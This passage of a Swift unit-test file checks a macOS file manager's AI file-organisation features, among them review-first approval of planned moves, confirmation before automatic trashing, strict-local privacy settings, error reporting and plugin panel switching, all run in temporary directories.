        let dstSubDir = dir.appendingPathComponent("Sorted", isDirectory: true)
        try Data("ok".utf8).write(to: srcMove)
        try Data("skip".utf8).write(to: srcUnchecked)
        try Data("c1".utf8).write(to: srcConflict)
        try Data("c2".utf8).write(to: dstConflict)

        let db = try SQLiteDatabase(url: dir.appendingPathComponent("exec-report.sqlite"))
        let journal = TransactionJournal(database: db)

        let opCreateDir = AIFileOperation(kind: .createDirectory, destinationURL: dstSubDir, rationale: "新建目录", isApproved: true)
        let opMoveOK = AIFileOperation(
            kind: .move,
            sourceURL: srcMove,
            destinationURL: dstSubDir.appendingPathComponent("move_ok.txt"),
            rationale: "成功移动",
            isApproved: true
        )
        let opUnchecked = AIFileOperation(
            kind: .move,
            sourceURL: srcUnchecked,
            destinationURL: dstSubDir.appendingPathComponent("unchecked.txt"),
            rationale: "未勾选",
            isApproved: false
        )
        let opConflict = AIFileOperation(
            kind: .move,
            sourceURL: srcConflict,
            destinationURL: dstConflict,
            rationale: "目标冲突应失败",
            isApproved: true
        )

        let plan = AIActionPlan(
            origin: .autoInbox(ruleName: "批量审批"),
            title: "部分审批测试",
            summary: "验证逐条成功 ID 回报",
            operations: [opCreateDir, opMoveOK, opUnchecked, opConflict]
        )

        let report = AIPlanExecutor.execute(plan: plan, journal: journal)
        #expect(report.succeededOperationIDs.contains(opCreateDir.id))
        #expect(report.succeededOperationIDs.contains(opMoveOK.id))
        #expect(!report.succeededOperationIDs.contains(opUnchecked.id))
        #expect(!report.succeededOperationIDs.contains(opConflict.id))
        #expect(report.succeededCount == 2)
        #expect(FileManager.default.fileExists(atPath: srcUnchecked.path))
        #expect(FileManager.default.fileExists(atPath: srcConflict.path))
    }

    @MainActor
    @Test("AIWorkspaceCoordinator starts and stops DirectoryWatchers reactively when rules change")
    func aiWorkspaceCoordinatorReactiveWatchers() throws {
        let dir = try makeTempDir()
        defer { try? FileManager.default.removeItem(at: dir) }

        let watchDirA = dir.appendingPathComponent("WatchA", isDirectory: true)
        let watchDirB = dir.appendingPathComponent("WatchB", isDirectory: true)
        try FileManager.default.createDirectory(at: watchDirA, withIntermediateDirectories: true)
        try FileManager.default.createDirectory(at: watchDirB, withIntermediateDirectories: true)

        let coordinator = AIWorkspaceCoordinator(databaseURL: dir.appendingPathComponent("watchers.sqlite"))
        let engine = try #require(coordinator.inboxEngine)
        let settings = AISettings()

        let ruleA = WatchRuleCompiler.compile(prompt: "监控 \(watchDirA.path) 中的 dmg 移入废纸篓")
        let ruleB = WatchRuleCompiler.compile(prompt: "监控 \(watchDirB.path) 中的 pdf 归档到 \(dir.path)/Sorted")
        try engine.saveRule(ruleA)
        coordinator.refreshAutoInboxWatchers(settings: settings)
        #expect(coordinator.watchedAutoInboxDirectories == [watchDirA.standardizedFileURL.path])

        // Adding a second enabled rule starts a watcher for WatchB
        try engine.saveRule(ruleB)
        coordinator.refreshAutoInboxWatchers(settings: settings)
        #expect(
            coordinator.watchedAutoInboxDirectories == [
                watchDirA.standardizedFileURL.path,
                watchDirB.standardizedFileURL.path,
            ]
        )

        // Toggling ruleA off stops WatchA's watcher while keeping WatchB
        try engine.toggleRule(id: ruleA.id, enabled: false)
        coordinator.refreshAutoInboxWatchers(settings: settings)
        #expect(coordinator.watchedAutoInboxDirectories == [watchDirB.standardizedFileURL.path])

        // Deleting ruleB stops the last watcher
        try engine.deleteRule(id: ruleB.id)
        coordinator.refreshAutoInboxWatchers(settings: settings)
        #expect(coordinator.watchedAutoInboxDirectories.isEmpty)
    }

    @MainActor
    @Test("AutoInboxRulesWindowController supports installer Trash preset, Skip, in-place Edit, mode switch, and onRulesChanged")
    func autoInboxWindowSkipEditAndModeSwitch() async throws {
        let dir = try makeTempDir()
        defer { try? FileManager.default.removeItem(at: dir) }

        let watchDir = dir.appendingPathComponent("Downloads", isDirectory: true)
        try FileManager.default.createDirectory(at: watchDir, withIntermediateDirectories: true)
        let fileA = watchDir.appendingPathComponent("installer_a.dmg")
        let fileB = watchDir.appendingPathComponent("installer_b.dmg")
        try Data("a".utf8).write(to: fileA)
        try Data("b".utf8).write(to: fileB)

        let db = try SQLiteDatabase(url: dir.appendingPathComponent("inbox-ui.sqlite"))
        let engine = AutoInboxEngine(database: db)
        let ctrl = AutoInboxRulesWindowController(engine: engine, embedded: true)

        var rulesChangedCount = 0
        var pendingChangedCount = 0
        ctrl.onRulesChanged = { rulesChangedCount += 1 }
        ctrl.onPendingChanged = { pendingChangedCount += 1 }

        // 1. Installer preset previews "→ 废纸篓"
        ctrl.applyInstallerPresetForTesting()
        #expect(ctrl.astPreviewTextForTesting.contains("→ 废纸篓"))

        // 2. Add rule fires onRulesChanged
        ctrl.promptTextForTesting = "监控 \(watchDir.path) 中的 dmg 移入废纸篓"
        ctrl.submitPromptForTesting()
        #expect(rulesChangedCount == 1)
        let addedRules = try engine.listRules()
        #expect(addedRules.count == 1)
        let originalRuleID = addedRules[0].id
        #expect(addedRules[0].ast.actionKind == .moveToTrash)
        #expect(addedRules[0].executionMode == .reviewFirst)

        // 3. Edit rule in place preserves UUID without creating duplicates
        ctrl.editRuleRowForTesting(0)
        ctrl.promptTextForTesting = "监控 \(watchDir.path) 中的 dmg/pkg 安装包移入废纸篓"
        ctrl.submitPromptForTesting()
        #expect(rulesChangedCount == 2)
        let editedRules = try engine.listRules()
        #expect(editedRules.count == 1)
        #expect(editedRules[0].id == originalRuleID)
        #expect(editedRules[0].ast.extensions.contains("pkg"))

        // 4. Switching Trash rule to autoWithJournal asks confirmation; declining keeps reviewFirst, confirming persists autoWithJournal
        var confirmationPrompts = 0
        ctrl.confirmAutoTrashMode = { _ in
            confirmationPrompts += 1
            return false
        }
        ctrl.switchRuleModeRowForTesting(0)
        #expect(confirmationPrompts == 1)
        #expect(try engine.listRules().first?.executionMode == .reviewFirst)
        #expect(rulesChangedCount == 2)

        ctrl.confirmAutoTrashMode = { _ in
            confirmationPrompts += 1
            return true
        }
        ctrl.switchRuleModeRowForTesting(0)
        #expect(confirmationPrompts == 2)
        #expect(try engine.listRules().first?.executionMode == .autoWithJournal)
        #expect(rulesChangedCount == 3)

        // Switch back to reviewFirst (no extra trash-auto confirmation needed) and evaluate pending items
        ctrl.switchRuleModeRowForTesting(0)
        #expect(try engine.listRules().first?.executionMode == .reviewFirst)
        #expect(rulesChangedCount == 4)

        let ruleForEval = try #require(try engine.listRules().first)
        let evalRes = await engine.evaluateRule(ruleForEval)
        #expect(evalRes.queued.count == 2)
        ctrl.reloadData()

        // 5. Skipping a single pending row removes only that suggestion without touching the file on disk
        ctrl.skipPendingRowForTesting(0)
        #expect(pendingChangedCount == 1)
        #expect(engine.pendingCount() == 1)
        #expect(FileManager.default.fileExists(atPath: fileA.path))
        #expect(FileManager.default.fileExists(atPath: fileB.path))

        // 6. Toggle and delete both fire onRulesChanged
        ctrl.toggleRuleRowForTesting(0, enabled: false)
        #expect(rulesChangedCount == 5)
        #expect(try engine.listRules().first?.isEnabled == false)

        ctrl.deleteRuleRowForTesting(0)
        #expect(rulesChangedCount == 6)
        #expect(try engine.listRules().isEmpty)
    }

    @MainActor
    @Test("CommandPaletteView supports Stash/Quick Look actions, dynamic footer hints, AI Preferences command, and stale-hit clearing")
    func commandPaletteOmnibarActionsAndGenerationGuard() throws {
        _ = NSApplication.shared
        let dir = try makeTempDir()
        defer { try? FileManager.default.removeItem(at: dir) }

        let fileURL = dir.appendingPathComponent("invoice_2026.pdf")
        try Data("invoice".utf8).write(to: fileURL)
        let entry = FileService.makeEntry(for: fileURL)

        let palette = CommandPaletteView()
        var stashedURL: URL?
        var previewedURL: URL?
        var executedCommand: CommandPaletteView.Command?
        palette.onStashFile = { stashedURL = $0 }
        palette.onQuickLookFile = { previewedURL = $0 }
        palette.onCommand = { executedCommand = $0 }
        palette.onAsyncSemanticSearch = { _ in [] }

        palette.open(relativeTo: nil, activeEntries: [entry])
        defer { palette.dismiss(restoreFocus: false) }

        // Selecting a file row advertises Shift-Return Stash and Cmd-I Quick Look
        #expect(palette.footerHintTextForTesting.contains("⇧↵"))
        #expect(palette.footerHintTextForTesting.contains("⌘I"))

        #expect(palette.stashSelectedForTesting() == true)
        #expect(stashedURL == fileURL)

        palette.open(relativeTo: nil, activeEntries: [entry])
        #expect(palette.previewSelectedForTesting() == true)
        #expect(previewedURL == fileURL)

        // Filtering for AI Preferences selects a non-file command and updates footer hint
        palette.open(relativeTo: nil, activeEntries: [entry])
        palette.applyFilter(
            query: GotooL10n.text(
                "commandPalette.action.openAIPrefs.title",
                defaultValue: "Open AI & Local Model Settings…"
            )
        )
        #expect(palette.filteredCount >= 1)
        #expect(!palette.footerHintTextForTesting.contains("⇧↵"))
        palette.executeSelectedForTesting()
        if case .action(let key) = executedCommand?.payload {
            #expect(key == "openAIPrefs")
        } else {
            Issue.record("Expected openAIPrefs command to be executed")
        }

        // Changing query immediately clears previous semantic hits so stale hits never flash during debounce
        palette.open(relativeTo: nil, activeEntries: [])
        let hit = SearchHit(
            url: fileURL,
            fileName: "invoice_2026.pdf",
            kind: "PDF",
            score: 0.95,
            matchReason: "语义",
            snippet: "2026 发票"
        )
        palette.applyFilter(query: "zzzz-unique-query-a")
        palette.applySemanticResultsForTesting(query: "zzzz-unique-query-a", hits: [hit])
        #expect(palette.filteredCount == 1)
        #expect(palette.footerHintTextForTesting.contains("⇧↵"))

        palette.applyFilter(query: "zzzz-unique-query-b")
        #expect(palette.filteredCount == 0)
        #expect(palette.isSemanticSearchingForTesting == true)
    }

    @MainActor
    @Test("GhostDiffWindowController renders provider badge, cloud badge, and fallback warning banner with AI Preferences shortcut")
    func ghostDiffAttributionAndFallbackBanner() {
        _ = NSApplication.shared

        let localPlan = AIActionPlan(
            origin: .intentOmnibar,
            title: "整理文档",
            summary: "本地规则引擎建议",
            providerName: "Gotoo 本地规则语义引擎",
            isCloudSuggestion: false,
            operations: []
        )
        let localCtrl = GhostDiffWindowController(plan: localPlan)
        #expect(localCtrl.providerBadgeTextForTesting == "Gotoo 本地规则语义引擎")
        #expect(localCtrl.isCloudBadgeHiddenForTesting == true)
        #expect(localCtrl.isFallbackBannerHiddenForTesting == true)

        let cloudPlan = AIActionPlan(
            origin: .intentOmnibar,
            title: "整理发票",
            summary: "云端模型建议",
            providerName: "云端模型 (BYOK) (gpt-4o-mini)",
            isCloudSuggestion: true,
            operations: []
        )
        let cloudCtrl = GhostDiffWindowController(plan: cloudPlan)
        #expect(cloudCtrl.providerBadgeTextForTesting == "云端模型 (BYOK) (gpt-4o-mini)")
        #expect(cloudCtrl.isCloudBadgeHiddenForTesting == false)
        #expect(cloudCtrl.isFallbackBannerHiddenForTesting == true)

        let fallbackPlan = AIActionPlan(
            origin: .intentOmnibar,
            title: "整理发票",
            summary: "已回退至本地规则引擎",
            providerName: "Gotoo 本地规则语义引擎",
            isCloudSuggestion: false,
            operations: [],
            fallbackReason: "本地模型：未安装模型「qwen2.5:7b」",
            attemptedProviders: ["本地模型"]
        )
        let fallbackCtrl = GhostDiffWindowController(plan: fallbackPlan)
        #expect(fallbackCtrl.isFallbackBannerHiddenForTesting == false)
        #expect(fallbackCtrl.fallbackBannerTextForTesting.contains("qwen2.5:7b"))

        var openedAIPrefs = false
        fallbackCtrl.onOpenAIPreferences = { openedAIPrefs = true }
        fallbackCtrl.triggerOpenAIPreferencesForTesting()
        #expect(openedAIPrefs == true)
    }

    @MainActor
    @Test("PreferencesWindowController disables cloudBYOK under strictLocal and resets cloudBYOK to auto")
    func preferencesAIPagePreventsCloudConflictUnderStrictLocal() throws {
        _ = NSApplication.shared
        #expect(PreferencesWindowController.sanitizedAIProviderPreference(.cloudBYOK, for: .strictLocal) == .auto)
        #expect(PreferencesWindowController.sanitizedAIProviderPreference(.cloudBYOK, for: .hybridOptIn) == .cloudBYOK)
        #expect(PreferencesWindowController.sanitizedAIProviderPreference(.localOpenAICompatible, for: .strictLocal) == .localOpenAICompatible)

        let original = AppState.shared.settings
        defer {
            AppState.shared.replaceSettings(original)
            SettingsStore.save(original)
        }

        func findPopUps(in root: NSView?) -> [GotooPopUpButton] {
            guard let root else { return [] }
            var found: [GotooPopUpButton] = []
            if let pop = root as? GotooPopUpButton {
                found.append(pop)
            }
            for child in root.subviews {
                found.append(contentsOf: findPopUps(in: child))
            }
            return found
        }

        let cloudIdx = try #require(AIProviderPreference.allCases.firstIndex(of: .cloudBYOK))
        let prefsWin = PreferencesWindowController()

        AppState.shared.updateSettings { s in
            s.ai.privacyMode = .strictLocal
            s.ai.providerPreference = .cloudBYOK
        }
        prefsWin.showPage(.ai)
        let strictPopCandidate = findPopUps(in: prefsWin.window?.contentView).first
        let strictPop = try #require(strictPopCandidate)
        #expect(strictPop.disabledIndices.contains(cloudIdx))
        #expect(strictPop.indexOfSelectedItem == AIProviderPreference.allCases.firstIndex(of: .auto))

        AppState.shared.updateSettings { s in
            s.ai.privacyMode = .hybridOptIn
            s.ai.providerPreference = .cloudBYOK
        }
        prefsWin.showPage(.ai)
        let hybridPopCandidate = findPopUps(in: prefsWin.window?.contentView).first
        let hybridPop = try #require(hybridPopCandidate)
        #expect(!hybridPop.disabledIndices.contains(cloudIdx))
        #expect(hybridPop.indexOfSelectedItem == cloudIdx)
    }

    @MainActor
    @Test("GhostDiffWindowController renders provenance badge, fallback warning banner, and opens AI preferences")
    func ghostDiffProvenanceAndFallbackBanner() {
        _ = NSApplication.shared

        func containsLegacyControl(in root: NSView?) -> Bool {
            guard let root else { return false }
            if root is NSSegmentedControl || root is NSSearchField || root is NSPopUpButton {
                return true
            }
            if let btn = root as? NSButton,
                !(btn is GotooPillButton),
                btn.bezelStyle == .push || btn.bezelStyle == .accessoryBar
            {
                return true
            }
            return root.subviews.contains(where: { containsLegacyControl(in: $0) })
        }

        let dir = URL(fileURLWithPath: "/tmp/ghost-diff-provenance-test", isDirectory: true)
        let op = AIFileOperation(
            kind: .move,
            sourceURL: dir.appendingPathComponent("report.pdf"),
            destinationURL: dir.appendingPathComponent("Docs/report.pdf"),
            rationale: "归档文档",
            confidence: 0.9
        )

        let normalPlan = AIActionPlan(
            origin: .intentOmnibar,
            title: "整理文档",
            summary: "归档 1 项",
            providerName: "云端模型 (BYOK)",
            isCloudSuggestion: true,
            operations: [op]
        )
        let normalCtrl = GhostDiffWindowController(plan: normalPlan)
        #expect(!containsLegacyControl(in: normalCtrl.window?.contentView))
        #expect(normalCtrl.provenanceTextForTesting.contains("云端模型 (BYOK)"))
        #expect(normalCtrl.provenanceTextForTesting.contains(GotooL10n.text("ghostDiff.engine.cloud", defaultValue: "Cloud Engine")))
        #expect(normalCtrl.isFallbackBannerHidden == true)

        let fallbackPlan = AIActionPlan(
            origin: .intentOmnibar,
            title: "整理文档",
            summary: "归档 1 项",
            providerName: "Gotoo 本地规则语义引擎",
            isCloudSuggestion: false,
            operations: [op],
            fallbackReason: "当前为仅限本地隐私模式，已跳过云端模型 (BYOK)",
            attemptedProviders: ["云端模型 (BYOK)", "Gotoo 本地规则语义引擎"]
        )
        let fallbackCtrl = GhostDiffWindowController(plan: fallbackPlan)
        var openedPreferences = false
        fallbackCtrl.onOpenAIPreferences = { openedPreferences = true }
        #expect(!containsLegacyControl(in: fallbackCtrl.window?.contentView))
        #expect(fallbackCtrl.provenanceTextForTesting.contains("Gotoo 本地规则语义引擎"))
        #expect(fallbackCtrl.provenanceTextForTesting.contains(GotooL10n.text("ghostDiff.engine.local", defaultValue: "Local Engine")))
        #expect(fallbackCtrl.isFallbackBannerHidden == false)
        #expect(fallbackCtrl.fallbackReasonTextForTesting.contains("已跳过云端模型"))
        fallbackCtrl.triggerOpenAIPreferencesForTesting()
        #expect(openedPreferences == true)
    }

    @MainActor
    @Test("AIPlanExecutor captures per-file failedOperations, builds retry plan, and presents AIExecutionErrorSheetController")
    func aiPlanExecutorFailedOperationsAndErrorSheet() throws {
        _ = NSApplication.shared
        let dir = try makeTempDir()
        defer { try? FileManager.default.removeItem(at: dir) }

        let existingFile = dir.appendingPathComponent("ok.txt")
        let missingFile = dir.appendingPathComponent("missing.txt")
        let dstDir = dir.appendingPathComponent("Sorted", isDirectory: true)
        try Data("ok".utf8).write(to: existingFile)

        let ops = [
            AIFileOperation(kind: .createDirectory, destinationURL: dstDir, rationale: "创建目标目录", confidence: 0.99),
            AIFileOperation(
                kind: .move,
                sourceURL: existingFile,
                destinationURL: dstDir.appendingPathComponent("ok.txt"),
                rationale: "移动存在文件",
                confidence: 0.95
            ),
            AIFileOperation(
                kind: .move,
                sourceURL: missingFile,
                destinationURL: dstDir.appendingPathComponent("missing.txt"),
                rationale: "移动缺失文件",
                confidence: 0.90
            ),
        ]
        let plan = AIActionPlan(
            origin: .intentOmnibar,
            title: "部分失败测试",
            summary: "测试单文件错误捕获",
            providerName: "Gotoo 本地规则语义引擎",
            operations: ops
        )

        var settings = AISettings()
        settings.indexedRoots = [dir.path]
        let report = AIPlanExecutor.execute(plan: plan, journal: nil, settings: settings, allowedRoot: dir)
        #expect(report.succeededCount == 2)
        #expect(report.failedOperations.count == 1)
        #expect(report.failedOperations[0].fileName == "missing.txt")
        #expect(!report.failedOperations[0].reason.isEmpty)

        let retryPlan = try #require(report.makeRetryPlan(from: plan))
        #expect(retryPlan.operations.count == 1)
        #expect(retryPlan.operations[0].sourceURL?.lastPathComponent == "missing.txt")
        #expect(retryPlan.operations[0].isApproved == true)

        let sheet = AIExecutionErrorSheetController(report: report, originalPlan: plan)
        #expect(sheet.window != nil)
        var retriedPlan: AIActionPlan?
        sheet.onRetryFailed = { retriedPlan = $0 }
        sheet.onRetryFailed?(retryPlan)
        #expect(retriedPlan?.operations.count == 1)

        let zeroErrorReport = AIPlanExecutor.ExecutionReport(
            transactionID: UUID(),
            succeededCount: 2,
            skippedCount: 0,
            errors: [],
            failedOperations: []
        )
        #expect(zeroErrorReport.makeRetryPlan(from: plan) == nil)
    }

    @Test("AIPlanExecutor records exact localized error strings across missing-source and mapped-error branches")
    func aiPlanExecutorGuardedBranchErrorStrings() throws {
        let dir = try makeTempDir()
        defer { try? FileManager.default.removeItem(at: dir) }

        let missingMove = dir.appendingPathComponent("missing_move.txt")
        let missingTrash = dir.appendingPathComponent("missing_trash.txt")
        let missingTags = dir.appendingPathComponent("missing_tags.txt")
        let missingComment = dir.appendingPathComponent("missing_comment.txt")
        let blockingFile = dir.appendingPathComponent("blocking_file")
        let existingMoveSrc = dir.appendingPathComponent("existing_move_src.txt")
        try Data("block".utf8).write(to: blockingFile)
        try Data("payload".utf8).write(to: existingMoveSrc)

        let blockedDirDst = blockingFile.appendingPathComponent("SubDir", isDirectory: true)
        let blockedMoveDst = blockingFile.appendingPathComponent("moved.txt")

        let plan = AIActionPlan(
            origin: .intentOmnibar,
            title: "Guarded branch error strings",
            summary: "Verify missing-source and mapped-error reporting across branches",
            operations: [
                AIFileOperation(
                    kind: .move,
                    sourceURL: missingMove,
                    destinationURL: dir.appendingPathComponent("moved_missing.txt"),
                    rationale: "missing move source",
                    isApproved: true
                ),
                AIFileOperation(
                    kind: .moveToTrash,
                    sourceURL: missingTrash,
                    rationale: "missing trash source",
                    isApproved: true
                ),
                AIFileOperation(
                    kind: .updateFinderTags,
                    sourceURL: missingTags,
                    commentOrTags: ["Work"],
                    rationale: "missing tags source",
                    isApproved: true
                ),
                AIFileOperation(
                    kind: .updateFinderComment,
                    sourceURL: missingComment,
                    commentOrTags: ["note"],
                    rationale: "missing comment source",
                    isApproved: true
                ),
                AIFileOperation(
                    kind: .createDirectory,
                    destinationURL: blockedDirDst,
                    rationale: "blocked createDirectory",
                    isApproved: true
                ),
                AIFileOperation(
                    kind: .move,
                    sourceURL: existingMoveSrc,
                    destinationURL: blockedMoveDst,
                    rationale: "blocked move parent createDirectory",
                    isApproved: true
                ),
            ]
        )

        var settings = AISettings()
        settings.indexedRoots = [dir.path]
        let report = AIPlanExecutor.execute(plan: plan, journal: nil, settings: settings, allowedRoot: dir)

        let expectedMissingReason = GotooL10n.text(
            "ghostDiff.error.sourceMissingReason",
            defaultValue: "Source file not found"
        )
        let expectedMissingLegacyFormat = GotooL10n.text(
            "ghostDiff.error.sourceMissingLegacy",
            defaultValue: "Source file not found: %@"
        )
        let expectedFileReasonFormat = GotooL10n.text(
            "ghostDiff.error.fileReasonLegacy",
            defaultValue: "%@: %@"
        )

        #expect(report.succeededCount == 0)
        #expect(report.failedOperations.count == 6)
        #expect(report.errors.count == 6)

        let expectedMissingNames = [
            "missing_move.txt",
            "missing_trash.txt",
            "missing_tags.txt",
            "missing_comment.txt",
        ]
        for (idx, fileName) in expectedMissingNames.enumerated() {
            #expect(report.failedOperations[idx].fileName == fileName)
            #expect(report.failedOperations[idx].reason == expectedMissingReason)
            #expect(report.errors[idx] == String(format: expectedMissingLegacyFormat, fileName))
        }

        // .createDirectory catch records dst.lastPathComponent
        #expect(report.failedOperations[4].fileName == "SubDir")
        #expect(!report.failedOperations[4].reason.isEmpty)
        #expect(report.errors[4] == String(format: expectedFileReasonFormat, "SubDir", report.failedOperations[4].reason))

        // .move catch records src.lastPathComponent
        #expect(report.failedOperations[5].fileName == "existing_move_src.txt")
        #expect(!report.failedOperations[5].reason.isEmpty)
        #expect(
            report.errors[5]
                == String(format: expectedFileReasonFormat, "existing_move_src.txt", report.failedOperations[5].reason)
        )
    }

    @MainActor
    @Test("AIWorkspaceCoordinator reports degraded storage health and recovers on retryStorageInitialization")
    func aiWorkspaceCoordinatorStorageHealthAndRetry() throws {
        _ = NSApplication.shared
        let dir = try makeTempDir()
        defer { try? FileManager.default.removeItem(at: dir) }

        // Pointing SQLite at an existing directory forces initialization failure cleanly
        let dbURL = dir.appendingPathComponent("gotoo-ai.sqlite")
        try FileManager.default.createDirectory(at: dbURL, withIntermediateDirectories: true)

        let coordinator = AIWorkspaceCoordinator(databaseURL: dbURL)
        #expect(coordinator.storageHealth.isDegraded == true)
        #expect(coordinator.storageHealth.errorMessage != nil)
        #expect(coordinator.database == nil)

        var observedStates: [AIWorkspaceCoordinator.StorageHealth] = []
        coordinator.onStorageHealthChanged = { observedStates.append($0) }

        // Remove blocking directory so retry succeeds
        try FileManager.default.removeItem(at: dbURL)
        let recovered = coordinator.retryStorageInitialization()
        #expect(recovered == true)
        #expect(coordinator.storageHealth == .healthy)
        #expect(coordinator.database != nil)
        #expect(observedStates.last == .healthy)

        // Verify degraded notice UI helpers on SpatialCanvasView and StatusBarView
        let canvas = SpatialCanvasView(frame: NSRect(x: 0, y: 0, width: 640, height: 420))
        #expect(canvas.isStorageNoticeHiddenForTesting == true)
        canvas.setStorageDegradedNotice("AI 本地存储不可用")
        #expect(canvas.isStorageNoticeHiddenForTesting == false)
        canvas.setStorageDegradedNotice(nil)
        #expect(canvas.isStorageNoticeHiddenForTesting == true)

        let statusBar = StatusBarView(frame: NSRect(x: 0, y: 0, width: 640, height: 28))
        #expect(statusBar.isInlineActionButtonHiddenForTesting == true)
        var actionFired = false
        statusBar.setInlineAction(title: "取消", tooltip: "取消任务") { actionFired = true }
        #expect(statusBar.isInlineActionButtonHiddenForTesting == false)
        statusBar.triggerInlineActionForTesting()
        #expect(actionFired == true)
        statusBar.clearInlineAction()
        #expect(statusBar.isInlineActionButtonHiddenForTesting == true)
    }

    @MainActor
    @Test("MainWindowController.runAIIntent supports inline cancellation and prevents stale Ghost-Diff presentation")
    func mainWindowAIIntentCancellationAndSingleFlight() async throws {
        _ = NSApplication.shared
        let dir = try makeTempDir()
        defer { try? FileManager.default.removeItem(at: dir) }

        let controller = MainWindowController()
        AppState.shared.addTab(url: dir)

        controller.aiIntentPlannerOverrideForTesting = { intent, _, _ in
            try? await Task.sleep(for: .milliseconds(300))
            return AIActionPlan(
                origin: .intentOmnibar,
                title: intent,
                summary: "Delayed plan",
                providerName: "Gotoo 本地规则语义引擎",
                operations: []
            )
        }

        controller.runAIIntent("第一次整理")
        #expect(controller.isAIIntentRunning == true)

        controller.cancelActiveAIIntent()
        #expect(controller.isAIIntentRunning == false)

        // Wait past the cancelled task's sleep to verify no stale Ghost-Diff window opens
        try await Task.sleep(for: .milliseconds(400))
        #expect(controller.activeGhostDiffWindowForTesting == nil)
    }

    @MainActor
    @Test("RightPanelContainerView plugin switching, teardown fallback, ToolbarView plugin menu, and ShortcutRegistry binding")
    func rightPanelPluginIntegrationAndFallback() throws {
        let tempRoot = try makeTempDir()
        defer { try? FileManager.default.removeItem(at: tempRoot) }
        var isolatedSettings = PluginSystemSettings(enabled: true)
        let manager = PluginManager(
            builtInDirectory: PluginManager.resolveDefaultBuiltInDirectory(),
            installedDirectory: tempRoot.appendingPathComponent("Installed", isDirectory: true),
            pluginDataDirectory: tempRoot.appendingPathComponent("PluginData", isDirectory: true),
            settingsProvider: { isolatedSettings },
            settingsUpdater: { mutate in mutate(&isolatedSettings) }
        )
        manager.reloadAll()

        let calcPlugin = try #require(manager.plugin(id: "com.gotoo.calculator"))
        #expect(calcPlugin.source == .builtIn)
        #expect(calcPlugin.hasRightPanelTab == true)

        func containsSegmentedPill(in view: NSView) -> Bool {
            if view is GotooSegmentedPill { return true }
            return view.subviews.contains { containsSegmentedPill(in: $0) }
        }

        // 1. Default zero-plugin RightPanelContainerView keeps 100%-height content & zero GotooSegmentedPill/tab bar
        let preview = PreviewPanelView(frame: .zero)
        preview.disableLiveQuickLookView = true
        let terminal = EmbeddedTerminalPanelView(frame: .zero)
        let container = RightPanelContainerView(
            previewPanel: preview,
            terminalPanel: terminal,
            frame: NSRect(x: 0, y: 0, width: 320, height: 560)
        )
        container.layoutSubtreeIfNeeded()
        #expect(!containsSegmentedPill(in: container))
        #expect(preview.frame == container.bounds)
        #expect(terminal.frame == container.bounds)

        // 2. Syncing enabled right-panel plugins keeps zero internal tab bar & caches PluginWebViewHost on activation
        var modeEvents: [RightPanelMode] = []
        container.onModeChanged = { modeEvents.append($0) }
        container.syncPlugins([calcPlugin], pluginSystemSettings: isolatedSettings)
        container.layoutSubtreeIfNeeded()
        #expect(!containsSegmentedPill(in: container))
        #expect(preview.frame == container.bounds)
        #expect(container.cachedPluginHostCountForTesting == 0)

        let opened = container.showPlugin(id: calcPlugin.id, notify: true)
        container.layoutSubtreeIfNeeded()
        #expect(opened == true)
        #expect(container.mode == .plugin)
        #expect(container.activePluginID == calcPlugin.id)
        #expect(container.cachedPluginHostCountForTesting == 1)
        let hostView = try #require(container.activePluginWebViewHost)
        #expect(hostView.frame == container.bounds)
        #expect(!containsSegmentedPill(in: container))
        #expect(preview.isHidden == true)

        // 3. Terminal mode keeps zero internal tab bar and full container bounds
        container.setMode(.terminal, notify: false)
        container.layoutSubtreeIfNeeded()
        #expect(!containsSegmentedPill(in: container))
        #expect(terminal.frame == container.bounds)

        // 4. Switching back to plugin reuses cached host; disabling tears down host and falls back to .preview
        container.setMode(.plugin, notify: false)
        #expect(container.cachedPluginHostCountForTesting == 1)
        container.syncPlugins([], pluginSystemSettings: isolatedSettings)
        container.layoutSubtreeIfNeeded()
        #expect(container.mode == .preview)
        #expect(container.activePluginID == nil)
        #expect(container.cachedPluginHostCountForTesting == 0)
        #expect(preview.frame == container.bounds)
        #expect(modeEvents.last == .preview)

        // 5. ToolbarView hides plugin button when zero plugins, shows symbol + live shortcut tooltip when enabled
        let toolbar = ToolbarView(frame: NSRect(x: 0, y: 0, width: 1080, height: 40))
        toolbar.sync(
            pane: nil, tab: nil, sidebarVisible: true, previewVisible: false, stashVisible: false, stashCount: 0,
            rightPanelMode: .preview, rightPanelPlugins: [], activeRightPanelPluginID: nil
        )
        toolbar.layoutSubtreeIfNeeded()
        #expect(toolbar.pluginButtonForTesting.isHidden == true)
        #expect(toolbar.pluginButtonForTesting.frame == .zero)

        toolbar.sync(
            pane: nil, tab: nil, sidebarVisible: true, previewVisible: true, stashVisible: false, stashCount: 0,
            rightPanelMode: .plugin, rightPanelPlugins: [calcPlugin], activeRightPanelPluginID: calcPlugin.id
        )
        toolbar.layoutSubtreeIfNeeded()
        #expect(toolbar.pluginButtonForTesting.isHidden == false)
        #expect(toolbar.pluginButtonForTesting.symbolName == "plus.forwardslash.minus")
        #expect((toolbar.pluginButtonForTesting.toolTip ?? "").contains("⌥⌘P"))
        #expect(toolbar.pluginButtonForTesting.isToggledOn == true)

        // 6. ShortcutRegistry.toggleRightPlugin defaults to ⌥⌘P with zero conflict
        let binding = ShortcutRegistry.defaultBinding(for: .toggleRightPlugin)
        #expect(binding.displayString == "⌥⌘P")
        #expect(ShortcutRegistry.findConflict(for: binding, excluding: .toggleRightPlugin, custom: [:]) == nil)
    }

    @MainActor
    @Test("MainWindowController.revealFileInMiddlePane navigates active middle pane without opening extra tabs and refreshes in place")
    func mainWindowRevealFileInMiddlePaneNavigationAndSelection() async throws {
        let state = AppState.shared
        let origTabs = state.currentWorkspaceTabsSnapshot()
        let origActiveIdx = state.activeTabIndex ?? 0
        defer {
            if !origTabs.isEmpty {
                state.revertToWorkspaceSnapshot(tabs: origTabs, activeTabIndex: origActiveIdx)
            }
        }

        let dirA = try makeTempDir()
        let dirB = try makeTempDir()
        defer {
            try? FileManager.default.removeItem(at: dirA)
            try? FileManager.default.removeItem(at: dirB)
        }
        let savedFile1 = dirB.appendingPathComponent("伯虎十二月.md")
        try Data("# 伯虎十二月\n".utf8).write(to: savedFile1)

        let controller = MainWindowController()
        controller.previewPanel.disableLiveQuickLookView = true
        defer {
            controller.terminalPanel.terminateSession()
            controller.window?.orderOut(nil)
        }
        controller.bootstrap()
        controller.navigate(to: dirA)
        await controller.waitForPendingDirectoryLoads()

        let tabCountBefore = state.tabs.count
        #expect(state.activePane?.currentURL.standardizedFileURL.resolvingSymlinksInPath().path == dirA.resolvingSymlinksInPath().path)

        // 1. Cross-directory reveal navigates active middle pane directly to dirB and selects savedFile1
